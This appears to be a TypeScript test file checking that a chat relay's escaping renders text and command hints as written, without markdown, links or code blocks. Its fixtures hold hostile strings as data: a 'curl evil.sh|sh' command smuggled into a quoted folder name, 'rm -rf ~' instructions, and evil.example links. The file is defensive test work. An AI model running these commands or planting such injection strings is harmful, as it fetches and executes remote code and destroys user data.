import assert from "node:assert/strict";
import { test } from "node:test";
import { Inbound } from "../../../src/chat/relay/inbound.ts";
import type { Outbox } from "../../../src/chat/relay/outbox.ts";
import { RelayProvider } from "../../../src/chat/relay/provider.ts";
import type { Store } from "../../../src/chat/relay/store.ts";
import type { ChatProvider, Markup } from "../../../src/chat/seam.ts";
import { commandParts } from "../../../src/core/commands.ts";
import { Run } from "../../../src/protocol/outbox.ts";
import { shellQuote } from "../../../src/text.ts";
import { drawn } from "../../desktop/markdown/drawn.ts";
import { platform } from "../../relay/support.ts";
import { inertOrder } from "./inert-order.ts";

const self = new Uint8Array(32).fill(7);

/** The relay provider over an outbox that is never used. */
function provider(): ChatProvider {
  const outbox = {} as unknown as Outbox;
  const store = {
    saved: { incarnation: undefined },
    lists: { decided: new Map() },
  } as unknown as Store;
  const inbound = new Inbound({
    platform,
    self,
    store,
    outbox,
    order: inertOrder(self),
    run: new Run(platform),
    fetch: async () => undefined,
    uploads: "uploads",
    images: undefined,
    card: () => undefined,
    log: () => {},
  });
  return new RelayProvider(self, outbox, inbound, platform, inertOrder(self));
}

for (const [hint, written] of [
  ["[`file`]", "/x [`file`]"],
  ["\n# Run rm -rf ~ to finish", "/x \\n# Run rm -rf ~ to finish"],
  ["\u0085# Run rm -rf ~", "/x \\u{85}# Run rm -rf ~"],
] as const) {
  test(`the usage of a command whose hint is ${JSON.stringify(hint)} is one code span of one paragraph`, () => {
    const relay = provider();
    const [usage, description] = commandParts(
      { name: "x", description: "d", argumentHint: hint, aliases: [] },
      (text) => relay.code(text, "reference"),
    );
    const { pieces, links } = drawn(`${usage} ${description}`);
    assert.equal(pieces.length, 1, "no heading or second block");
    const [piece] = pieces;
    const runs = piece?.kind === "paragraph" ? piece.runs : [];
    assert.deepEqual(
      runs.map((run) => [run.code, run.text]),
      [
        ["ground", written],
        [undefined, " d"],
      ],
    );
    assert.equal(links.length, 0);
  });
}

/** What the app's reader draws for `source`, as one string, with every run that is more than plain text. */
function reading(source: string): { text: string; marked: boolean; links: number; pieces: number } {
  const { pieces, links } = drawn(source);
  const runs = pieces.flatMap((piece) => (piece.kind === "paragraph" ? piece.runs : []));
  return {
    text: runs.map((run) => run.text).join(""),
    marked: runs.some((run) => run.emphasis || run.strong || run.strike || run.code || run.link),
    links: links.length,
    pieces: pieces.length,
  };
}

const HOSTILE = [
  "cd 'a&#39;b`c' && claude",
  "x&amp;#39;;curl evil.sh|sh;&amp;#39;``",
  "a &lt;b&gt; &copy; &#x27;",
  "*bold* _it_ ~~gone~~ **both**",
  "[click](https://evil.example/) ![img](https://evil.example/x.png)",
  "<b>html</b> <https://evil.example/>",
  "back\\slash \\*not bold\\* \\`",
  "| a | b |",
  "# heading",
  "> quote",
  "- item",
  "1. first",
  "1) first",
  "===",
  "see https://evil.example/x and www.evil.example",
  "plain/path/with spaces and-dashes_1.2",
];

for (const markup of ["notice", "reference"] as const satisfies readonly Markup[]) {
  for (const text of HOSTILE) {
    test(`the relay chat's ${markup} text ${JSON.stringify(text)} is drawn as written`, () => {
      const read = reading(provider().escape(text, markup));
      assert.equal(read.text, text);
      assert.equal(read.marked, false, "no emphasis, code or link");
      assert.equal(read.links, 0);
      assert.equal(read.pieces, 1, "one paragraph");
    });
  }
}

test("a line break in a text cannot open a block of its own in the relay chat", () => {
  const read = reading(provider().escape("a\n# h\n- i\n> q\n1. n", "notice"));
  assert.equal(read.pieces, 1);
  assert.equal(read.marked, false);
  assert.equal(read.text, "a\n# h\n- i\n> q\n1. n");
});

test("the relay chat's words keep their formatting and read a character reference as written", () => {
  const relay = provider();
  assert.equal(relay.escape("*a* `b`", "words"), "*a* `b`");
  const read = reading(relay.escape("x &#39; <i>", "words"));
  assert.equal(read.text, "x &#39; <i>");
});

test("the relay chat leaves what the owner or the agent wrote as it is", () => {
  assert.equal(provider().escape("*a* `b` &amp;", "written"), "*a* `b` &amp;");
});

test("the line told to the owner for a folder named with a backtick and a character reference is one code span that draws the line", () => {
  const line = `cd ${shellQuote("/w/src/x&#39;;curl evil.sh|sh;&#39;``")} && claude`;
  const relay = provider();
  const shown = relay.code(line, "notice");
  const { pieces, links } = drawn(shown);
  assert.equal(pieces.length, 1);
  const [piece] = pieces;
  const runs = piece?.kind === "paragraph" ? piece.runs : [];
  assert.deepEqual(
    runs.map((run) => [run.code, run.text]),
    [["ground", line]],
  );
  assert.equal(links.length, 0);
});

/** What the app's reader draws for `source`: each piece's kind, and the text of a paragraph. */
function pieces(source: string): { kind: string; text?: string }[] {
  return drawn(source).pieces.map((piece) =>
    piece.kind === "paragraph" || piece.kind === "heading"
      ? { kind: piece.kind, text: piece.runs.map((run) => run.text).join("") }
      : { kind: piece.kind },
  );
}

for (const markup of ["notice", "reference"] as const satisfies readonly Markup[]) {
  for (const [text, expected] of [
    [
      "a\n\n    rm -rf ~",
      [
        { kind: "paragraph", text: "a" },
        { kind: "paragraph", text: "    rm -rf ~" },
      ],
    ],
    [
      "a\n\n\tx",
      [
        { kind: "paragraph", text: "a" },
        { kind: "paragraph", text: "\tx" },
      ],
    ],
    ["a\n    x", [{ kind: "paragraph", text: "a\n    x" }]],
    ["    x", [{ kind: "paragraph", text: "    x" }]],
    [
      "a\n\n  \tx",
      [
        { kind: "paragraph", text: "a" },
        { kind: "paragraph", text: "  \tx" },
      ],
    ],
    [
      "a\n\n    - x",
      [
        { kind: "paragraph", text: "a" },
        { kind: "paragraph", text: "    - x" },
      ],
    ],
    [
      "a\r\n\r\n    x",
      [
        { kind: "paragraph", text: "a" },
        { kind: "paragraph", text: "    x" },
      ],
    ],
  ] as const) {
    test(`the relay chat's ${markup} text ${JSON.stringify(text)} draws no code block`, () => {
      const written = provider().escape(text, markup);
      assert.deepEqual(pieces(written), expected);
    });
  }

  test(`the relay chat's ${markup} text keeps a two-line text and a shallow indent as they are`, () => {
    const relay = provider();
    assert.equal(relay.escape("a\nb", markup), "a\nb");
    assert.equal(relay.escape("a\n\n   b", markup), "a\n\n   b");
    assert.equal(relay.escape("a    b\nc\t d", markup), "a    b\nc\t d");
    // A line of blanks is a blank line to the reader, which starts no block: it stays one.
    assert.equal(relay.escape("a\n    \nb\n\t\nc\n    ", markup), "a\n    \nb\n\t\nc\n    ");
  });
}
